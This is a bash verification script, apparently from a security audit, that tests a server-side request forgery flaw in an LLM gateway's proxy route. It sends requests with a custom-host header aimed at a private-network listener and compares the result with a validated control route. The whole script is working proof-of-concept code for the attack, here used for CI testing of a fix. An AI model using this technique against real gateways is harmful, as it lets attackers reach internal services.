#!/usr/bin/env bash
# PTK-SSRF-01 — Automated differential verification script.
#
# Runs the SSRF proof against a live gateway and a private-network listener,
# then reports PASS/FAIL with an exit code suitable for CI.
#
# Design principles (per security review):
#   - Each HTTP request is sent exactly once.
#   - HTTP status and response body are captured together in a single call.
#   - Each test uses a unique request identifier so listener evidence can be
#     unambiguously attributed to a specific test.
#   - The verdict requires actual listener evidence, not just HTTP status codes.
#   - Listener hit detection uses request-identifier matching, not file size.
#
# Exit codes:
#   0  = VULNERABLE (proof confirmed: proxy route reaches internal host AND
#                       listener recorded it; validated route blocks it AND
#                       listener recorded nothing new)
#   1  = NOT VULNERABLE (fix appears applied: both routes block private host
#                       AND listener records neither request)
#   2  = PREFLIGHT FAILURE (gateway not reachable, listener not reachable,
#                           missing dependencies, etc.)
#   3  = INCONCLUSIVE (results do not match any expected pattern)
#
# Usage:
#   GATEWAY=http://127.0.0.1:8787 \
#   INTERNAL_IP=172.17.0.1 \
#   PORT=9009 \
#   ./scripts/verify_ssrf.sh
set -euo pipefail

###############################################################################
# Configuration
###############################################################################
GATEWAY="${GATEWAY:-http://127.0.0.1:8787}"
INTERNAL_IP="${INTERNAL_IP:-172.17.0.1}"
PORT="${PORT:-9009}"
HIT="/tmp/ptk-ssrf-hit.json"

VULN_ROUTE="${GATEWAY}/v1/proxy/openai/chat/completions"
CTRL_ROUTE="${GATEWAY}/v1/chat/completions"
CUSTOM_HOST="http://${INTERNAL_IP}:${PORT}"

# Unique request identifiers for each test (embedded in the request body)
VULN_ID="ptk-ssrf-verify-$(date +%s)-vuln"
CTRL_ID="ptk-ssrf-verify-$(date +%s)-ctrl"

PAYLOAD_VULN="{\"model\":\"gpt-4o\",\"messages\":[{\"role\":\"user\",\"content\":\"${VULN_ID}\"}]}"
PAYLOAD_CTRL="{\"model\":\"gpt-4o\",\"messages\":[{\"role\":\"user\",\"content\":\"${CTRL_ID}\"}]}"

###############################################################################
# Helpers
###############################################################################
log()  { printf '[verify] %s\n' "$*"; }
err()  { printf '[verify][ERROR] %s\n' "$*" >&2; }

check_dependency() {
  if ! command -v "$1" >/dev/null 2>&1; then
    err "missing dependency: $1"
    exit 2
  fi
}

# Perform a single HTTP request and capture status + body together.
# Usage: http_once <method> <url> <body> <headers...>
# Sets globals: HTTP_ONCE_STATUS, HTTP_ONCE_BODY
http_once() {
  local method="$1"; shift
  local url="$1"; shift
  local body="$1"; shift
  local tmp
  tmp="$(mktemp)"
  local rc=0
  local raw_status
  raw_status=$(curl -s -m 15 -o "$tmp" -w '%{http_code}' -X "$method" "$url" -d "$body" "$@" 2>/dev/null) || rc=$?
  # Normalize: curl can already emit '000' on failure; avoid double '000000'
  if [ "$rc" -ne 0 ] || [ -z "$raw_status" ]; then
    HTTP_ONCE_STATUS="000"
  else
    HTTP_ONCE_STATUS="$raw_status"
  fi
  HTTP_ONCE_BODY="$(cat "$tmp" 2>/dev/null || echo "")"
  rm -f "$tmp"
}

# Perform a single HTTP status-only check (preflight).
# Usage: http_status_once <url>
# Sets global: HTTP_STATUS_CODE
http_status_once() {
  local url="$1"
  local tmp
  tmp="$(mktemp)"
  local rc=0
  local raw_status
  raw_status=$(curl -s -m 5 -o "$tmp" -w '%{http_code}' "$url" 2>/dev/null) || rc=$?
  if [ "$rc" -ne 0 ] || [ -z "$raw_status" ]; then
    HTTP_STATUS_CODE="000"
  else
    HTTP_STATUS_CODE="$raw_status"
  fi
  rm -f "$tmp"
}

# Check if the listener hit file contains a request with the given unique ID.
# Sets global: LISTENER_HIT (0 or 1)
check_listener_hit() {
  local expected_id="$1"
  LISTENER_HIT=0
  if [ -f "$HIT" ]; then
    if python3 -c "
import json, sys
try:
    data = json.load(open('$HIT'))
    body = data.get('body', '')
    if '${expected_id}' in body:
        sys.exit(0)
    else:
        sys.exit(1)
except Exception:
    sys.exit(1)
" 2>/dev/null; then
      LISTENER_HIT=1
    fi
  fi
}

###############################################################################
# Pre-flight checks
###############################################################################
log "Pre-flight checks"
check_dependency curl
check_dependency python3

# Gateway reachable?
http_status_once "${GATEWAY}/"
if [ "$HTTP_STATUS_CODE" = "000" ]; then
  err "gateway not reachable at ${GATEWAY}"
  err "  start with: npx tsx src/start-server.ts --port=8787 --headless"
  exit 2
fi
log "gateway reachable at ${GATEWAY} (HTTP ${HTTP_STATUS_CODE})"

# Listener reachable on private address?
http_status_once "http://${INTERNAL_IP}:${PORT}/"
if [ "$HTTP_STATUS_CODE" = "000" ]; then
  err "listener not reachable at http://${INTERNAL_IP}:${PORT}/"
  err "  start: python3 pocs/internal_listener.py ${INTERNAL_IP} ${PORT} ${HIT}"
  exit 2
fi
log "listener reachable at http://${INTERNAL_IP}:${PORT}/ (HTTP ${HTTP_STATUS_CODE})"

# Reset the hit file so we start clean
rm -f "$HIT"
: > "$HIT"

###############################################################################
# Test 1: Vulnerable route — should reach internal host (SSRF confirmed)
###############################################################################
log "Test 1: vulnerable route POST /v1/proxy/* (no requestValidator)"

http_once POST "$VULN_ROUTE" "$PAYLOAD_VULN" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: ${CUSTOM_HOST}"

VULN_CODE="${HTTP_ONCE_STATUS}"
VULN_BODY="${HTTP_ONCE_BODY}"

log "  vulnerable route HTTP: ${VULN_CODE}"
log "  vulnerable route body: ${VULN_BODY}"

sleep 1

check_listener_hit "$VULN_ID"
VULN_LISTENER_HIT="${LISTENER_HIT}"

if [ "$VULN_LISTENER_HIT" = "1" ]; then
  log "  listener recorded request with ID '${VULN_ID}' — SSRF CONFIRMED at listener level"
else
  log "  listener recorded nothing matching request ID '${VULN_ID}'"
fi

###############################################################################
# Test 2: Control route — should be blocked by requestValidator
###############################################################################
log "Test 2: control route POST /v1/* (with requestValidator)"

http_once POST "$CTRL_ROUTE" "$PAYLOAD_CTRL" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: ${CUSTOM_HOST}"

CTRL_CODE="${HTTP_ONCE_STATUS}"
CTRL_BODY="${HTTP_ONCE_BODY}"

log "  control route HTTP: ${CTRL_CODE}"
log "  control route body: ${CTRL_BODY}"

sleep 1

check_listener_hit "$CTRL_ID"
CTRL_LISTENER_HIT="${LISTENER_HIT}"

if [ "$CTRL_LISTENER_HIT" = "1" ]; then
  log "  WARNING: listener recorded control request with ID '${CTRL_ID}' — validator may be bypassed"
else
  log "  listener did not record control request ID '${CTRL_ID}' — validator working at listener level"
fi

###############################################################################
# Verdict
###############################################################################
echo ""
echo "============================================"
echo "PTK-SSRF-01 VERDICT"
echo "============================================"

if [ "$VULN_CODE" = "200" ] && [ "$VULN_LISTENER_HIT" = "1" ] \
   && [ "$CTRL_CODE" = "400" ] && [ "$CTRL_LISTENER_HIT" = "0" ]; then
  echo "STATUS: VULNERABLE (proof confirmed)"
  echo "  - /v1/proxy/* returns HTTP 200 AND listener recorded the request — SSRF confirmed"
  echo "  - /v1/* returns HTTP 400 AND listener recorded nothing — validator working"
  echo "  - Fix: add requestValidator to /v1/proxy/*"
  exit 0
elif [ "$VULN_CODE" = "400" ] && [ "$CTRL_CODE" = "400" ] \
     && [ "$VULN_LISTENER_HIT" = "0" ] && [ "$CTRL_LISTENER_HIT" = "0" ]; then
  echo "STATUS: NOT VULNERABLE (fix appears applied)"
  echo "  - Both routes block private host (HTTP 400)"
  echo "  - Listener recorded neither request — validator confirmed at listener level"
  echo "  - /v1/proxy/* now has requestValidator"
  exit 1
else
  echo "STATUS: INCONCLUSIVE"
  echo "  - vulnerable route:       HTTP ${VULN_CODE}, listener hit: ${VULN_LISTENER_HIT}"
  echo "  - control route:          HTTP ${CTRL_CODE}, listener hit: ${CTRL_LISTENER_HIT}"
  exit 3
fi
